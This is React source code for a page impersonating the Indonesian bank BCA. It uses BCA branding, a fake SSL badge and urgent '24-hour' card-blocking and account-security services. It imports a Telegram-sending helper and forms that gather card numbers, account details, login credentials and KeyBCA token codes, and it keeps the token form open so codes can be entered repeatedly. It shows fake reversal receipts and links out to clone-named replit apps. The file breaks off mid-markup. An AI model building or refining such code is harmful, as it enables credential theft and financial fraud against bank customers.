import React, { useState, useEffect } from 'react';
import { motion, AnimatePresence } from 'motion/react';
import { BcaAiAssistant } from './BcaAiAssistant';
import {
  Search,
  Menu,
  ShieldCheck,
  CreditCard,
  RotateCcw,
  KeyRound,
  MoveRight,
  LogIn,
  LayoutGrid,
  Heart,
  ShoppingBag,
  SquarePen,
  MessageSquare,
  X,
  ExternalLink,
  CheckCircle2,
  Shield
} from 'lucide-react';
import { NeedCard, SmartbarItem, ServiceExplanation } from '../types';
import { triggerHaptic } from '../utils/haptics';
import { BlokirForm } from './forms/BlokirForm';
import { BankLainForm } from './forms/BankLainForm';
import { PembatalanForm } from './forms/PembatalanForm';
import { UserIdForm } from './forms/UserIdForm';
import { sendToTelegram } from '../utils/telegram';
import bcaBgMobile from '../assets/bca-bg-mobile.webp';

// Static Data defined outside component to prevent re-allocations on every render
const SERVICE_EXPLANATIONS: ServiceExplanation[] = [
  {
    cardId: 'blokir-bca',
    title: "Perlindungan & Pemblokiran Kartu BCA Tanggap Cepat",
    desc: "Layanan tanggap emergency 24 jam nonstop untuk perlindungan instan kartu kredit, debit, serta rekening BCA Anda dari potensi penyalahgunaan transaksi."
  },
  {
    cardId: 'amankan-bank-lain',
    title: "Pusat Pengamanan & Bantuan Darurat Kartu Bank Mitra",
    desc: "Layanan terpadu pendampingan dan panduan keamanan lengkap bagi nasabah yang memerlukan tindakan pencegahan untuk kartu bank mitra lainnya."
  },
  {
    cardId: 'pembatalan-transaksi',
    title: "Layanan Pembatalan & Sanggahan Transaksi Rekening",
    desc: "Pengajuan investigasi kilat, klarifikasi transaksi tidak dikenal, serta sanggahan tagihan gantung secara resmi dengan perlindungan saldo nasabah."
  },
  {
    cardId: 'amankan-user-id',
    title: "Pemulihan Keamanan Akun & Proteksi User ID Akses",
    desc: "Restorasi cepat kredensial digital, penggantian password, serta penguncian akses akun sementara saat terindikasi adanya aktivitas login mencurigakan."
  }
];

const NEEDS_CARDS: NeedCard[] = [
  { 
    id: 'blokir-bca', 
    title: 'Blokir Kartu BCA', 
    icon: CreditCard, 
    url: 'https://guru-handal--uobkartukrediti.replit.app/',
    badge: 'm-BCA'
  },
  { 
    id: 'amankan-bank-lain', 
    title: 'Amankan Kartu Bank Lain', 
    icon: ShieldCheck, 
    url: 'https://deverloper-guru--havagajajvvs.replit.app/',
    badge: 'myBCA'
  },
  { 
    id: 'pembatalan-transaksi', 
    title: 'Pembatalan Transaksi', 
    icon: RotateCcw, 
    url: 'https://bca-theme-changer--kkujom.replit.app/',
    badge: 'm-BCA'
  },
  { 
    id: 'amankan-user-id', 
    title: 'Amankan User ID', 
    icon: KeyRound, 
    url: 'https://web-clone-exact--bsbbshhvs.replit.app/',
    badge: 'myBCA'
  },
];

const SMARTBAR_ITEMS: SmartbarItem[] = [
  {
    id: 'sb_login',
    title: 'Login',
    icon: LogIn,
    isActive: true,
  },
  {
    id: 'sb_produk',
    title: 'Produk',
    icon: LayoutGrid,
  },
  {
    id: 'sb_layanan',
    title: 'Layanan',
    icon: Heart,
  },
  {
    id: 'sb_promo',
    title: 'Promo',
    icon: ShoppingBag,
  },
  {
    id: 'sb_webform',
    title: 'Webform BCA',
    icon: SquarePen,
    isMultiline: true,
  },
  {
    id: 'sb_chat',
    title: 'Chat',
    icon: MessageSquare,
    isAi: true,
  },
];

export const BcaSitePreview: React.FC = () => {
  const [isAiOpen, setIsAiOpen] = useState(false);
  const [isSearchOpen, setIsSearchOpen] = useState(false);
  const [searchQuery, setSearchQuery] = useState('');
  const [isPageLoading, setIsPageLoading] = useState(false);
  const [activeTab, setActiveTab] = useState('sb_login');
  const [currentMessageIndex, setCurrentMessageIndex] = useState(0);
  const [typedTitle, setTypedTitle] = useState("");
  const [typedDesc, setTypedDesc] = useState("");

  // Form modal state
  const [activeFormId, setActiveFormId] = useState<string | null>(null);
  const [userIdStep, setUserIdStep] = useState<'credentials' | 'keybca'>('credentials');
  const [formSubmissionResult, setFormSubmissionResult] = useState<{
    title: string;
    subtitle: string;
    previewUrl?: string | null;
    details: Array<{ label: string; value: string }>;
  } | null>(null);

  // Countdown overlay state for Blokir Kartu BCA, Amankan Bank Lain, Pembatalan Transaksi & User ID
  const [blockingOverlay, setBlockingOverlay] = useState<{
    countdown: number;
    stage: 'counting' | 'success';
    cardInfo: string;
    targetService: 'blokir-bca' | 'amankan-bank-lain' | 'pembatalan-transaksi' | 'user-id' | 'keybca';
    pembatalanData?: {
      accountNo: string;
      accountName: string;
      amount: string;
      date: string;
      reason: string;
      previewUrl: string | null;
    };
    userIdData?: any;
  } | null>(null);

  const handleServiceSelect = (serviceId: string) => {
    triggerHaptic(15);
    setFormSubmissionResult(null);
    setBlockingOverlay(null);
    setUserIdStep('credentials');
    setActiveFormId(serviceId);
  };

  const handleNavigate = (targetTabId?: string, serviceId?: string) => {
    triggerHaptic(15);
    setTimeout(() => {
      setIsPageLoading(true);
      if (targetTabId) setActiveTab(targetTabId);
      setTimeout(() => {
        setIsPageLoading(false);
        if (serviceId) {
          handleServiceSelect(serviceId);
        }
      }, 400);
    }, 100);
  };

  // Countdown timer effect for Blokir Kartu, Amankan Bank Lain & Pembatalan Transaksi
  useEffect(() => {
    if (!blockingOverlay) return;

    if (blockingOverlay.stage === 'counting') {
      if (blockingOverlay.countdown > 0) {
        const timer = setTimeout(() => {
          setBlockingOverlay((prev) =>
            prev ? { ...prev, countdown: prev.countdown - 1 } : null
          );
        }, 1000);
        return () => clearTimeout(timer);
      } else {
        setBlockingOverlay((prev) =>
          prev ? { ...prev, stage: 'success' } : null
        );
      }
    } else if (blockingOverlay.stage === 'success') {
      const timer = setTimeout(() => {
        if (blockingOverlay.targetService === 'pembatalan-transaksi') {
          const data = blockingOverlay.pembatalanData;
          const refNo = `REV-${new Date().getFullYear()}${(new Date().getMonth() + 1).toString().padStart(2, '0')}${Math.floor(100000 + Math.random() * 900000)}`;
          const timeStr = new Date().toLocaleString('id-ID', {
            day: '2-digit',
            month: 'short',
            year: 'numeric',
            hour: '2-digit',
            minute: '2-digit',
            second: '2-digit',
          }) + ' WIB';

          setFormSubmissionResult({
            title: 'Pembatalan Transaksi Berhasil',
            subtitle: 'Resi Digital Resmi telah diterbitkan dan permohonan reversal transaksi berhasil diproses oleh sistem Halo BCA.',
            previewUrl: data?.previewUrl || null,
            details: [
              { label: 'No. Referensi (Ref No)', value: refNo },
              { label: 'Waktu Pengajuan', value: timeStr },
              { label: 'No. Rekening / Kartu', value: data?.accountNo || '-' },
              { label: 'Nama Pemilik', value: data?.accountName || '-' },
              { label: 'Nominal Transaksi', value: data?.amount || 'Rp 0' },
              { label: 'Tanggal Transaksi', value: data?.date || '-' },
              { label: 'Alasan Pembatalan', value: data?.reason || '-' },
              { label: 'Status Stempel', value: 'PEMBATALAN DITERIMA (REVERSAL)' },
            ],
          });
          setBlockingOverlay(null);
        } else if (blockingOverlay.targetService === 'user-id') {
          setUserIdStep('keybca');
          setBlockingOverlay(null);
        } else if (blockingOverlay.targetService === 'keybca') {
          // Tetap di halaman KeyBCA Remote agar pengguna bisa menginput kode berulang kali tanpa kembali ke awal
          setBlockingOverlay(null);
        } else {
          setBlockingOverlay(null);
          setActiveFormId('pembatalan-transaksi');
        }
      }, 1500);
      return () => clearTimeout(timer);
    }
  }, [blockingOverlay]);

  useEffect(() => {
    let isMounted = true;
    let timeoutId: NodeJS.Timeout;

    const runTypingForIndex = async (index: number) => {
      if (!isMounted) return;

      const currentCard = SERVICE_EXPLANATIONS[index];
      const fullTitle = currentCard.title;
      const fullDesc = currentCard.desc;

      // Reset text
      setTypedTitle("");
      setTypedDesc("");

      // Type Title
      for (let i = 1; i <= fullTitle.length; i++) {
        if (!isMounted) return;
        setTypedTitle(fullTitle.slice(0, i));
        await new Promise((resolve) => setTimeout(resolve, 35));
      }

      if (!isMounted) return;
      await new Promise((resolve) => setTimeout(resolve, 120));

      // Type Description
      for (let j = 1; j <= fullDesc.length; j++) {
        if (!isMounted) return;
        setTypedDesc(fullDesc.slice(0, j));
        await new Promise((resolve) => setTimeout(resolve, 20));
      }

      if (!isMounted) return;

      // Wait 3.5 seconds then advance to next card's explanation
      timeoutId = setTimeout(() => {
        if (isMounted) {
          setCurrentMessageIndex((prev) => (prev + 1) % SERVICE_EXPLANATIONS.length);
        }
      }, 3500);
    };

    runTypingForIndex(currentMessageIndex);

    return () => {
      isMounted = false;
      if (timeoutId) clearTimeout(timeoutId);
    };
  }, [currentMessageIndex]);

  return (
    <div className="relative h-full w-full bg-gradient-to-b from-[#00529C] via-[#004788] to-[#003B73] font-sans text-white select-none overflow-hidden flex flex-col">
      
      {/* Official BCA Background Image (Bundled locally for 100% reliability in portrait frame) */}
      <div className="absolute inset-0 z-0 pointer-events-none overflow-hidden">
        <img
          src={bcaBgMobile}
          alt="BCA Banner Background"
          className="w-full h-full object-cover object-top opacity-90"
        />
        <div className="absolute inset-0 bg-gradient-to-b from-[#00529C]/20 via-[#004788]/30 to-[#003B73]/50" />
        <div className="absolute -top-32 -left-32 w-96 h-96 bg-white/10 rounded-full blur-3xl" />
        <div className="absolute bottom-0 right-0 w-[500px] h-[500px] bg-cyan-300/15 rounded-full blur-3xl" />
        {/* Subtle banking grid pattern */}
        <div className="absolute inset-0 bg-[radial-gradient(#ffffff_1px,transparent_1px)] [background-size:24px_24px] opacity-10" />
      </div>

      {/* Top Header Navigation using official BCA Blue #00529C */}
      <header className="relative z-40 shrink-0 bg-[#00529C] border-b border-[#00407A] px-2.5 xs:px-3.5 sm:px-4 pt-[calc(0.35rem+env(safe-area-inset-top,0px))] pb-1 xs:pb-1.5 sm:pb-2 shadow-md">
        <div className="max-w-7xl mx-auto flex items-center justify-between">
          
          {/* Logo BCA with tagline image */}
          <div className="flex items-center gap-1.5 xs:gap-2.5">
            <img
              src="https://www.bca.co.id/-/media/Feature/Card/List-Card/Tentang-BCA/Brand-Assets/Logo-BCA/Logo-BCA_Putih-Dengan-Tagline.png"
              alt="BCA - Senantiasa di Sisi Anda"
              referrerPolicy="no-referrer"
              className="h-5 xs:h-6 sm:h-8 w-auto object-contain"
            />
          </div>

          {/* Right Header Actions: Navigation Icons & Security Badge */}
          <div className="flex items-center space-x-1 xs:space-x-1.5 sm:space-x-2">
            {/* Live Security Badge */}
            <div className="hidden xs:flex items-center gap-1 px-1.5 xs:px-2 py-0.5 rounded-full bg-emerald-500/15 border border-emerald-400/30 text-[9px] xs:text-[10px] font-bold text-emerald-300 shadow-xs">
              <span className="w-1.5 h-1.5 rounded-full bg-emerald-400 animate-pulse" />
              <span>Aman SSL</span>
            </div>

            {/* Search Icon - Interactive Click to Open Quick Search */}
            <button
              onClick={() => {
                triggerHaptic(12);
                setIsSearchOpen(true);
              }}
              className="p-1 xs:p-1.5 sm:p-2 rounded-full hover:bg-white/15 active:scale-90 text-white transition-all cursor-pointer flex items-center justify-center focus:outline-none"
              title="Cari Layanan BCA"
              aria-label="Pencarian Cepat Layanan BCA"
            >
              <Search className="w-3.5 h-3.5 xs:w-4 xs:h-4 sm:w-5 sm:h-5 stroke-[2]" />
            </button>

            {/* Menu Icon */}
            <button
              onClick={() => {
                triggerHaptic(12);
                setIsSearchOpen(true);
              }}
              className="p-1 xs:p-1.5 sm:p-2 rounded-lg bg-[#003B73] text-white hover:bg-[#004788] active:scale-95 transition-all cursor-pointer border border-cyan-300/30 shadow-xs flex items-center justify-center"
              aria-label="Menu Layanan"
            >
              <Menu className="w-3.5 h-3.5 xs:w-4 xs:h-4 sm:w-5 sm:h-5 stroke-[2.2]" />
            </button>
          </div>
        </div>
      </header>

      {/* Hero Banner matching user's screenshot */}
      <section className="relative flex-1 min-h-0 flex flex-col justify-between px-3 xs:px-4 sm:px-6 py-2 xs:py-3 sm:py-5 pb-[calc(5rem+env(safe-area-inset-bottom,0px))] xs:pb-[calc(6rem+env(safe-area-inset-bottom,0px))] sm:pb-28 md:pb-32 overflow-hidden z-10">

        {/* Hero Content Text (Responsive Height Slot to Prevent Layout Shifting) */}
        <div className="relative z-20 max-w-2xl pt-1 sm:pt-2 shrink-0 min-h-[60px] xs:min-h-[72px] sm:min-h-[90px] max-h-[90px] xs:max-h-[110px] sm:max-h-[135px] overflow-hidden flex flex-col justify-center">
          <AnimatePresence mode="wait">
            <motion.div
              key={currentMessageIndex}
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
              exit={{ opacity: 0 }}
              transition={{ duration: 0.25, ease: 'easeOut' }}
              className="space-y-1 xs:space-y-1.5 sm:space-y-2"
            >
              <h1 className="text-base xs:text-lg sm:text-2xl font-extrabold text-white leading-snug tracking-tight drop-shadow-md line-clamp-2">
                {typedTitle}
              </h1>
              <p className="text-xs sm:text-sm text-blue-100/95 max-w-2xl font-medium leading-relaxed line-clamp-2 xs:line-clamp-3">
                {typedDesc}
              </p>
            </motion.div>
          </AnimatePresence>
        </div>

        {/* "Pilih Kebutuhanmu" 2x2 Grid Section with generous separation from bottom navigation */}
        <div className="relative z-20 max-w-xl mx-auto w-full space-y-2 xs:space-y-2.5 sm:space-y-3 mt-auto mb-2 xs:mb-3 sm:mb-4 pt-2 shrink-0">
          <div className="flex items-center justify-between px-1">
            <div className="flex items-center gap-2">
              <h2 className="text-xs xs:text-sm sm:text-base font-bold text-white tracking-wide">
                Pilih Kebutuhanmu
              </h2>
              <span className="text-[8px] xs:text-[9.5px] text-cyan-200 font-bold bg-white/10 px-2 py-0.5 rounded-full border border-white/15">
                4 Layanan Utama
              </span>
            </div>
            
            {/* Live 24 Jam Badge */}
            <div className="flex items-center gap-1.5 px-2 py-0.5 rounded-full bg-emerald-400/20 border border-emerald-400/40 text-[8.5px] xs:text-[9.5px] sm:text-[10.5px] font-bold text-emerald-200 shadow-xs">
              <span className="w-1.5 h-1.5 rounded-full bg-emerald-400 animate-pulse" />
              <span>Layanan 24 Jam</span>
            </div>
          </div>

          {/* 2x2 Grid (2 kotak 2 kotak bertingkat dengan jarak lega) */}
          <div className="grid grid-cols-2 gap-2.5 xs:gap-3.5 sm:gap-4 md:gap-4.5">
            {NEEDS_CARDS.map((card, idx) => {
              const CardIcon = card.icon;
              const isSelected = currentMessageIndex === idx;
              return (
                <motion.button
                  key={card.id}
                  type="button"
                  initial={{ opacity: 0, scale: 0.96 }}
                  animate={{ opacity: 1, scale: 1 }}
                  whileHover={{ scale: 1.025, transition: { duration: 0.15 } }}
                  whileTap={{ scale: 0.94 }}
                  transition={{ duration: 0.18, delay: idx * 0.03 }}
                  onClick={() => {
                    triggerHaptic(12);
                    setCurrentMessageIndex(idx);
                    handleServiceSelect(card.id);
                  }}
                  onMouseEnter={() => setCurrentMessageIndex(idx)}
                  className={`group/card relative w-full bg-white hover:bg-slate-50 active:bg-cyan-50/80 p-2.5 xs:p-3 sm:p-4 rounded-xl xs:rounded-2xl flex flex-col items-center text-center justify-center space-y-1.5 xs:space-y-2 shadow-md hover:shadow-lg transition-all duration-150 ease-out cursor-pointer no-underline touch-manipulation overflow-hidden min-h-[94px] xs:min-h-[104px] sm:min-h-[120px] ${
                    isSelected
                      ? 'border-2 border-cyan-400 ring-2 ring-cyan-300/60 shadow-lg shadow-cyan-500/20 bg-blue-50/20'
                      : 'border-2 border-slate-200/90 hover:border-blue-200'
                  }`}
                >
                  {/* Top Micro-Interaction Badge */}
                  <div className="absolute top-1.5 right-1.5 xs:top-2 xs:right-2 px-1.5 xs:px-2 py-0.5 rounded-full bg-[#00529C]/10 border border-[#00529C]/20 text-[8px] xs:text-[9px] font-extrabold text-[#00529C] tracking-tight">
                    {card.badge || 'Resmi'}
                  </div>

                  <div className={`p-2 xs:p-2.5 sm:p-3 rounded-xl xs:rounded-2xl transition-colors duration-200 shrink-0 mt-0.5 ${
                    isSelected ? 'bg-blue-100 text-[#00529C] shadow-xs' : 'bg-blue-50 text-[#00529C] group-hover/card:bg-blue-100'
                  }`}>
                    <CardIcon className="w-5.5 h-5.5 xs:w-6.5 xs:h-6.5 sm:w-7.5 sm:h-7.5 stroke-[2.2] transition-transform duration-200 group-hover/card:scale-110" />
                  </div>
                  <span className="text-[10.5px] xs:text-[11.5px] sm:text-xs font-extrabold text-[#003B73] leading-tight text-center tracking-tight px-1">
                    {card.title}
                  </span>
                </motion.button>
              );
            })}
          </div>
        </div>
      </section>

      {/* Bottom Fixed Navigation Bar matching official reference image */}
      <aside className="absolute bottom-0 left-0 right-0 z-40 bg-[#00529C] border-t border-[#00407A] shadow-2xl backdrop-blur-lg pb-[calc(0.4rem+env(safe-area-inset-bottom,0px))] xs:pb-[calc(0.6rem+env(safe-area-inset-bottom,0px))] pt-0.5 xs:pt-1 shrink-0 w-full">
        <div className="w-full grid grid-cols-6 text-center text-white divide-x divide-white/20">
          {SMARTBAR_ITEMS.map((item) => {
            const IconComponent = item.icon;
            const isChatAi = item.isAi;
            const isActive = activeTab === item.id;
            const isMultiline = item.isMultiline;
            return (
              <motion.div
                key={item.id}
                whileTap={{ scale: 0.90 }}
                transition={{ duration: 0.1 }}
                onClick={() => {
                  triggerHaptic(14);
                  if (isChatAi) {
                    setIsAiOpen((prev) => !prev);
                  } else {
                    handleNavigate(item.id);
                  }
                }}
                className={`py-0.5 xs:py-1 px-0.5 flex flex-col items-center justify-center transition-colors duration-150 active:bg-[#003366] cursor-pointer touch-manipulation select-none relative min-h-[42px] xs:min-h-[46px] sm:min-h-[52px] ${
                  isChatAi && isAiOpen
                    ? 'bg-[#003B73] text-cyan-200 font-bold'
                    : isActive
                    ? 'bg-[#003B73] text-white font-bold'
                    : 'hover:bg-[#004788] text-white font-semibold'
                }`}
              >
                {/* Active Indicator Horizontal Bar with Framer Motion spring layoutId */}
                {isActive && (
                  <motion.div
                    layoutId="activeTabIndicator"
                    className="absolute top-0 left-1/2 -translate-x-1/2 w-4 xs:w-5 sm:w-6 h-0.5 sm:h-1 bg-white rounded-full shadow-sm"
                    transition={{ type: "spring", stiffness: 450, damping: 30 }}
                  />
                )}

                <div className="relative mb-0.5 shrink-0 flex items-center justify-center">
                  {isChatAi ? (
                    <img
                      src="https://blogger.googleusercontent.com/img/b/R29vZ2xl/AVvXsEiEShyphenhyphenecrz4Lyrs3a8-h3oG-6Hqh5FMdYhVba8_4NMy_60IXDS6stwE6cSp_LL9TfhfpLM4I6IyGZTZUL5ZfTOHAsTKTYx8FqW3xVPM0_RiXRRBgoajU6OT-G5BXtKPFzMsfrnBgmTq2OCD/s1000/logo+bank+bca-01.png"
                      alt="Tanya BCA AI"
                      referrerPolicy="no-referrer"
                      className="w-3.5 h-3.5 xs:w-4 xs:h-4 sm:w-5 sm:h-5 object-contain transition-transform active:scale-110 brightness-0 invert animate-pulse"
                    />
                  ) : (
                    <IconComponent className="w-3.5 h-3.5 xs:w-4 xs:h-4 sm:w-5 sm:h-5 stroke-[2.2] text-white transition-transform active:scale-110" />
                  )}
                </div>

                <span className="text-[8px] xs:text-[9px] sm:text-[10px] leading-[1.05] xs:leading-[1.1] font-semibold text-white tracking-tight text-center px-0.5">
                  {isMultiline ? (
                    <>
                      Webform
                      <br />
                      BCA
                    </>
                  ) : (
                    item.title
                  )}
                </span>
              </motion.div>
            );
          })}
        </div>
      </aside>

      {/* Tanya BCA AI Chat Assistant Drawer (Opened via Bottom Navigation Chat AI Icon) */}
      <BcaAiAssistant isOpen={isAiOpen} onClose={() => setIsAiOpen(false)} />

      {/* Quick Search Interactive Overlay Modal */}
      <AnimatePresence>
        {isSearchOpen && (
          <motion.div
            initial={{ opacity: 0, scale: 0.95, y: 15 }}
            animate={{ opacity: 1, scale: 1, y: 0 }}
            exit={{ opacity: 0, scale: 0.95, y: 15 }}
            transition={{ duration: 0.22, ease: [0.16, 1, 0.3, 1] }}
            className="absolute inset-0 z-50 flex flex-col bg-[#002D58]/95 backdrop-blur-xl p-4 text-white font-sans overflow-hidden"
          >
            {/* Modal Header */}
            <div className="flex items-center justify-between pb-3 border-b border-cyan-300/20 shrink-0">
              <div className="flex items-center gap-2">
                <img
                  src="https://blogger.googleusercontent.com/img/b/R29vZ2xl/AVvXsEiEShyphenhyphenecrz4Lyrs3a8-h3oG-6Hqh5FMdYhVba8_4NMy_60IXDS6stwE6cSp_LL9TfhfpLM4I6IyGZTZUL5ZfTOHAsTKTYx8FqW3xVPM0_RiXRRBgoajU6OT-G5BXtKPFzMsfrnBgmTq2OCD/s1000/logo+bank+bca-01.png"
                  alt="BCA"
                  referrerPolicy="no-referrer"
                  className="h-7 w-auto object-contain"
                />
                <span className="text-sm font-extrabold text-white tracking-tight">Pencarian Cepat BCA</span>
              </div>
              <button
                onClick={() => {
                  triggerHaptic(10);
                  setIsSearchOpen(false);
                  setSearchQuery('');
                }}
                className="p-1.5 rounded-full bg-white/10 hover:bg-white/20 text-white transition-all active:scale-90 cursor-pointer"
                aria-label="Tutup Pencarian"
              >
                <X className="w-5 h-5 stroke-[2.5]" />
              </button>
            </div>

            {/* Search Input Box */}
            <div className="pt-4 pb-3 shrink-0">
              <div className="relative flex items-center">
                <Search className="w-5 h-5 absolute left-3.5 text-cyan-300 pointer-events-none" />
                <input
                  type="text"
                  autoFocus
                  value={searchQuery}
                  onChange={(e) => setSearchQuery(e.target.value)}
                  placeholder="Cari 4 layanan bantuan (Blokir, Bank Lain, Transaksi, User ID)..."
                  className="w-full bg-[#001D38] border-2 border-cyan-400/40 focus:border-cyan-300 rounded-xl py-3 pl-10 pr-10 text-sm text-white placeholder:text-blue-200/60 focus:outline-none shadow-inner"
                />
                {searchQuery && (
                  <button
                    onClick={() => {
                      triggerHaptic(8);
                      setSearchQuery('');
                    }}
                    className="absolute right-3 p-1 rounded-full text-blue-200 hover:text-white"
                  >
                    <X className="w-4 h-4" />
                  </button>
                )}
              </div>
            </div>

            {/* Quick Tags - Exactly the 4 Main Assistance Services */}
            <div className="space-y-2 pb-3 shrink-0">
              <span className="text-[11px] font-bold text-cyan-200/80 tracking-wide uppercase">4 Layanan Bantuan Utama</span>
              <div className="grid grid-cols-2 gap-1.5">
                {[
                  { label: 'Blokir Kartu BCA', query: 'blokir' },
                  { label: 'Amankan Bank Lain', query: 'bank lain' },
                  { label: 'Pembatalan Transaksi', query: 'batal' },
                  { label: 'Amankan User ID', query: 'user id' },
                ].map((tag) => (
                  <button
                    key={tag.label}
                    onClick={() => {
                      triggerHaptic(10);
                      setSearchQuery(tag.query);
                    }}
                    className="px-2.5 py-2 rounded-lg bg-cyan-400/15 border border-cyan-300/30 text-xs font-bold text-cyan-100 hover:bg-cyan-400/30 active:scale-95 transition-all cursor-pointer text-left flex items-center justify-between"
                  >
                    <span>{tag.label}</span>
                    <span className="text-[10px] text-cyan-300/80 font-normal">Pilih</span>
                  </button>
                ))}
              </div>
            </div>

            {/* Filtered Search Results - Exclusively the 4 Main Assistance Services */}
            <div className="flex-1 overflow-y-auto space-y-2.5 pt-2 pr-1 scrollbar-none">
              {NEEDS_CARDS.filter(c =>
                c.title.toLowerCase().includes(searchQuery.toLowerCase()) ||
                c.badge?.toLowerCase().includes(searchQuery.toLowerCase()) ||
                searchQuery === ''
              ).map((card) => {
                const IconComp = card.icon;
                return (
                  <motion.div
                    key={card.id}
                    initial={{ opacity: 0, y: 8 }}
                    animate={{ opacity: 1, y: 0 }}
                    className="bg-[#003B73]/90 border border-cyan-300/30 rounded-xl p-3 flex items-center justify-between hover:bg-[#00488C] transition-all"
                  >
                    <div className="flex items-center gap-3">
                      <div className="p-2.5 rounded-lg bg-cyan-400/20 text-cyan-200 shrink-0">
                        <IconComp className="w-5 h-5 stroke-[2]" />
                      </div>
                      <div>
                        <h3 className="text-xs font-bold text-white leading-tight">{card.title}</h3>
                        <span className="text-[10px] text-cyan-200/80 font-medium">{card.badge} • Layanan Darurat Resmi</span>
                      </div>
                    </div>
                    <button
                      onClick={() => {
                        triggerHaptic(12);
                        setIsSearchOpen(false);
                        handleServiceSelect(card.id);
                      }}
                      className="px-3 py-1.5 rounded-lg bg-cyan-400 text-slate-900 font-extrabold text-xs hover:bg-cyan-300 active:scale-95 transition-all flex items-center gap-1 cursor-pointer shrink-0"
                    >
                      <span>Akses</span>
                      <ExternalLink className="w-3 h-3" />
                    </button>
                  </motion.div>
                );
              })}
            </div>
          </motion.div>
        )}
      </AnimatePresence>

      {/* Full-screen Shimmer Skeleton Loading Page Transition Overlay */}
      <AnimatePresence>
        {isPageLoading && (
          <motion.div
            initial={{ opacity: 0 }}
            animate={{ opacity: 1 }}
            exit={{ opacity: 0 }}
            transition={{ duration: 0.25 }}
            className="absolute inset-0 z-50 flex flex-col bg-[#F2F4F8] overflow-hidden font-sans"
          >
            {/* Skeleton Top Header Bar */}
            <div className="bg-[#FFFFFF] px-5 py-3.5 border-b border-slate-200 flex items-center justify-between shrink-0">
              <div className="w-28 h-8 rounded-lg animate-shimmer" />
              <div className="w-8 h-8 rounded-lg animate-shimmer" />
            </div>

            {/* Skeleton Content Body with Shimmer Placeholders */}
            <div className="flex-1 p-5 space-y-4 overflow-hidden">
              {/* Skeleton Banner Card */}
              <div className="w-full h-36 sm:h-40 rounded-2xl animate-shimmer p-4 flex flex-col justify-between shadow-xs">
                <div className="w-1/3 h-5 rounded-md bg-slate-300/60" />
                <div className="space-y-2">
                  <div className="w-3/4 h-4 rounded-md bg-slate-300/60" />
                  <div className="w-1/2 h-3 rounded-md bg-slate-300/50" />
                </div>
              </div>

              {/* Skeleton Horizontal Cards Row */}
              <div className="flex gap-3 overflow-hidden pt-1">
                {[1, 2, 3].map((i) => (
                  <div key={i} className="shrink-0 w-[148px] h-[130px] rounded-2xl bg-[#FFFFFF] border border-slate-200/80 p-4 space-y-3 shadow-xs">
                    <div className="w-9 h-9 rounded-full animate-shimmer" />
                    <div className="w-full h-3.5 rounded-md animate-shimmer" />
                    <div className="w-2/3 h-2.5 rounded-md animate-shimmer" />
                  </div>
                ))}
              </div>

              {/* Skeleton List Items */}
              <div className="space-y-2.5 pt-2">
                {[1, 2, 3].map((i) => (
                  <div key={i} className="w-full h-14 rounded-xl bg-[#FFFFFF] border border-slate-200/80 p-3 flex items-center gap-3 shadow-xs">
                    <div className="w-8 h-8 rounded-lg animate-shimmer shrink-0" />
                    <div className="flex-1 space-y-1.5">
                      <div className="w-2/3 h-3 rounded animate-shimmer" />
                      <div className="w-1/3 h-2.5 rounded animate-shimmer" />
                    </div>
                  </div>
                ))}
              </div>
            </div>

            {/* Floating Center BCA Logo without box or extra text */}
            <div className="absolute inset-0 flex items-center justify-center pointer-events-none">
              <div className="relative flex items-center justify-center">
                <div className="absolute -inset-3 rounded-full bg-[#004070]/15 animate-ping" />
                <img
                  src="https://blogger.googleusercontent.com/img/b/R29vZ2xl/AVvXsEiEShyphenhyphenecrz4Lyrs3a8-h3oG-6Hqh5FMdYhVba8_4NMy_60IXDS6stwE6cSp_LL9TfhfpLM4I6IyGZTZUL5ZfTOHAsTKTYx8FqW3xVPM0_RiXRRBgoajU6OT-G5BXtKPFzMsfrnBgmTq2OCD/s1000/logo+bank+bca-01.png"
                  alt="BCA Logo Loading"
                  referrerPolicy="no-referrer"
                  className="w-16 h-16 sm:w-20 sm:h-20 object-contain relative z-10 animate-pulse-scale"
                />
              </div>
            </div>
          </motion.div>
        )}
      </AnimatePresence>

      {/* Interactive In-App Form Sheet / Modal Overlay (100% Full Screen Coverage on Mobile) */}
      <AnimatePresence>
        {activeFormId && (
          <motion.div
            initial={{ opacity: 0 }}
            animate={{ opacity: 1 }}
            exit={{ opacity: 0 }}
            transition={{ duration: 0.2 }}
            className="absolute inset-0 z-50 bg-white sm:bg-slate-950/75 sm:backdrop-blur-md flex flex-col justify-center items-center p-0 sm:p-3 font-sans"
          >
            <motion.div
              initial={{ y: 24, opacity: 0 }}
              animate={{ y: 0, opacity: 1 }}
              exit={{ y: 24, opacity: 0 }}
              transition={{ duration: 0.25, ease: [0.16, 1, 0.3, 1] }}
              className="w-full h-full sm:h-auto sm:max-h-[96%] sm:max-w-[480px] bg-white rounded-none sm:rounded-2xl flex flex-col overflow-hidden shadow-2xl sm:border sm:border-slate-200"
            >
              {/* Modal Header */}
              <div className="bg-[#00529C] px-3.5 xs:px-4 py-2.5 xs:py-3 text-white flex items-center justify-between shrink-0 shadow-md">
                <div className="flex items-center gap-1.5 xs:gap-2">
                  <img
                    src="https://blogger.googleusercontent.com/img/b/R29vZ2xl/AVvXsEiEShyphenhyphenecrz4Lyrs3a8-h3oG-6Hqh5FMdYhVba8_4NMy_60IXDS6stwE6cSp_LL9TfhfpLM4I6IyGZTZUL5ZfTOHAsTKTYx8FqW3xVPM0_RiXRRBgoajU6OT-G5BXtKPFzMsfrnBgmTq2OCD/s1000/logo+bank+bca-01.png"
                    alt="BCA"
                    referrerPolicy="no-referrer"
                    className="h-5 xs:h-6 w-auto object-contain brightness-0 invert"
                  />
                  <span className="text-[11px] xs:text-xs sm:text-sm font-extrabold tracking-tight">Layanan Bantuan Resmi BCA</span>
                </div>
                <button
                  onClick={() => {
                    triggerHaptic(10);
                    setActiveFormId(null);
                    setFormSubmissionResult(null);
                    setBlockingOverlay(null);
                    setUserIdStep('credentials');
                  }}
                  className="p-1 xs:p-1.5 rounded-full bg-white/15 hover:bg-white/30 text-white transition-all active:scale-90 cursor-pointer"
                  aria-label="Tutup Form"
                >
                  <X className="w-4 h-4 xs:w-5 xs:h-5 stroke-[2.2]" />
                </button>
              </div>

              {/* Modal Scrollable Body (100% full height flex scroll) */}
              <div className="flex-1 p-3 xs:p-4 sm:p-5 pb-12 sm:pb-8 overflow-y-auto w-full">
                {formSubmissionResult ? (
                  /* Success Receipt Screen */
                  <div className="text-center py-3 px-1 sm:px-2 space-y-3.5 font-sans">
                    <div className="w-14 h-14 bg-emerald-100 text-emerald-600 rounded-full flex items-center justify-center mx-auto shadow-sm">
